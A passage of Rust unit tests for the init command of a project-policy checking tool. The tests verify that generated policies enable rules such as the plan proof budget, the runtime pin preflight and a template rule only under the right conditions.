        let rule = catalog.get(id).expect("rule is in the catalog");
        let ctx = Ctx {
            root,
            policy: &policy,
            catalog: &catalog,
            files: &files,
            ratchet: &ratchet,
            changed: None,
            base: None,
            today: clock::today(),
            allow_commands: false,
            overlay: None,
        };
        checks::run_one(rule, &ctx).expect("check runs")
    }

    #[test]
    fn a_fresh_install_declares_every_root_entry_it_created() {
        let scratch = Scratch::new("init");
        let root = scratch.0.as_path();
        std::fs::write(root.join("Gemfile"), "source \"https://rubygems.org\"\n").expect("Gemfile");
        std::fs::create_dir_all(root.join("app")).expect("app");
        std::fs::write(root.join("app/order.rb"), "class Order\nend\n").expect("order.rb");

        let catalog = Catalog::builtin().expect("builtin catalog");
        init_for_test(root, &catalog);

        let findings = findings_for(root, "L4.ROOT_FILES_ARE_DECLARED");
        assert!(
            findings.is_empty(),
            "sf init left its own scaffolding undeclared: {:?}",
            findings.iter().map(|f| f.key.clone()).collect::<Vec<_>>()
        );
    }

    #[test]
    fn a_fresh_install_leaves_the_plan_budget_off_until_there_is_a_plan() {
        let scratch = Scratch::new("plan-budget");
        let root = scratch.0.as_path();
        let catalog = Catalog::builtin().expect("builtin catalog");

        init_for_test(root, &catalog);

        let policy = Policy::load(root).expect("generated policy loads");
        assert!(
            !policy.any_instance_enabled("L4.PLAN_PROOF_BUDGET"),
            "the next-steps index is not a plan the budget can measure"
        );
    }

    #[test]
    fn an_existing_plan_turns_the_plan_budget_on() {
        let scratch = Scratch::new("plan-budget-existing");
        let root = scratch.0.as_path();
        std::fs::create_dir_all(root.join("plans")).expect("plans directory");
        std::fs::write(
            root.join("plans/checkout.md"),
            "# Checkout\n\n**Exit condition:** checkout works.\n\n## Acceptance criteria\n\n- [ ] A shopper can pay.\n  (proof: deferred:the flow is not built)\n",
        )
        .expect("plan");
        let catalog = Catalog::builtin().expect("builtin catalog");

        init_for_test(root, &catalog);

        let policy = Policy::load(root).expect("generated policy loads");
        assert!(
            policy.any_instance_enabled("L4.PLAN_PROOF_BUDGET"),
            "an existing scoped plan makes the budget meaningful"
        );
    }

    fn init_with_l2(root: &Path) -> Policy {
        let catalog = Catalog::builtin().expect("builtin catalog");
        run(
            root,
            &catalog,
            &InitOptions {
                name: "probe".to_string(),
                languages: vec!["typescript".to_string()],
                layers: vec!["L2".to_string()],
                force: false,
                plan: None,
                answers: None,
                rules_document: None,
            },
        )
        .expect("sf init succeeds");
        Policy::load(root).expect("generated policy loads")
    }

    #[test]
    fn a_fresh_install_leaves_the_runtime_preflight_off_until_something_is_pinned() {
        let scratch = Scratch::new("runtime-pin-none");
        let policy = init_with_l2(scratch.0.as_path());
        assert!(!policy.any_instance_enabled("L2.RUNNING_TOOLCHAIN_MATCHES_THE_PIN"));
    }

    #[test]
    fn a_pinned_runtime_turns_the_runtime_preflight_on() {
        let scratch = Scratch::new("runtime-pin-some");
        std::fs::write(scratch.0.join(".nvmrc"), "20\n").expect(".nvmrc");
        let policy = init_with_l2(scratch.0.as_path());
        assert!(policy.any_instance_enabled("L2.RUNNING_TOOLCHAIN_MATCHES_THE_PIN"));
    }

    #[test]
    fn a_template_rule_is_enabled_and_verifiable_after_init() {
        let scratch = Scratch::new("template-rule");
        let root = scratch.0.as_path();
        let catalog = Catalog::builtin().expect("builtin catalog");

        // Answers that activate a template: a web client fetching through a
        // query cache instantiates `no-fetch-inside-an-effect`.
        let answers = crate::interview::Answers {
            version: 1,
            answers: [
                ("kind".to_string(), "web-client".to_string()),
                ("client_data".to_string(), "react-query".to_string()),
            ]
            .into_iter()
            .collect(),
        };
        let interview = crate::interview::Interview::load().expect("interview loads");
        let plan = crate::interview::plan(&interview, &answers).expect("plan");
        run(
            root,
            &catalog,
            &InitOptions {
                name: "probe".to_string(),
                languages: vec!["typescript".to_string()],
                layers: vec!["L1".to_string()],
                force: false,
                plan: Some(plan),
                answers: Some(answers),
                rules_document: None,
            },
        )
        .expect("sf init succeeds");

        const RULE: &str = "L1.NO_FETCH_INSIDE_AN_EFFECT";
        let policy = Policy::load(root).expect("generated policy loads");

        // Front 1: the generated policy switches the template rule on. Before
        // the fix the rule's yaml and fixture were written but no policy entry
        // was, so `sf check` skipped it — enabled nowhere, enforced never.
        assert!(
            policy.any_instance_enabled(RULE),
            "template rule was written but never enabled in the generated policy"
        );

        // Fronts 1+2 together: `sf verify` proves the rule fires against the
        // generated mutation fixture. This is what fails without the rules-dir
        // copy — the fixture runner rebuilds a builtin-only catalog extended
        // from the fixture's own rules dir, and a template rule is not builtin,
        // so the fixture has nothing to trip.
        let mut local = Catalog::builtin().expect("builtin catalog");
        local
            .extend_from_dir(&root.join(RULES_DIR))
            .expect("local rules load");
        let outcomes =
            crate::verify::run(root, &policy, &local, Some(RULE), false).expect("verify runs");
        let outcome = outcomes
            .iter()
            .find(|o| o.rule == RULE)
            .expect("verify considered the template rule");
        assert!(
            outcome.fired,
            "the generated fixture did not prove the rule fires: {}",
            outcome.detail
        );
    }

    fn init_for_test(root: &Path, catalog: &Catalog) {
        run(
            root,
            catalog,
            &InitOptions {
                name: "probe".to_string(),
                languages: vec!["ruby".to_string()],
                layers: vec!["L4".to_string()],
                force: false,
                plan: None,
                answers: None,
                rules_document: None,
            },
        )
        .expect("sf init succeeds");
    }
}
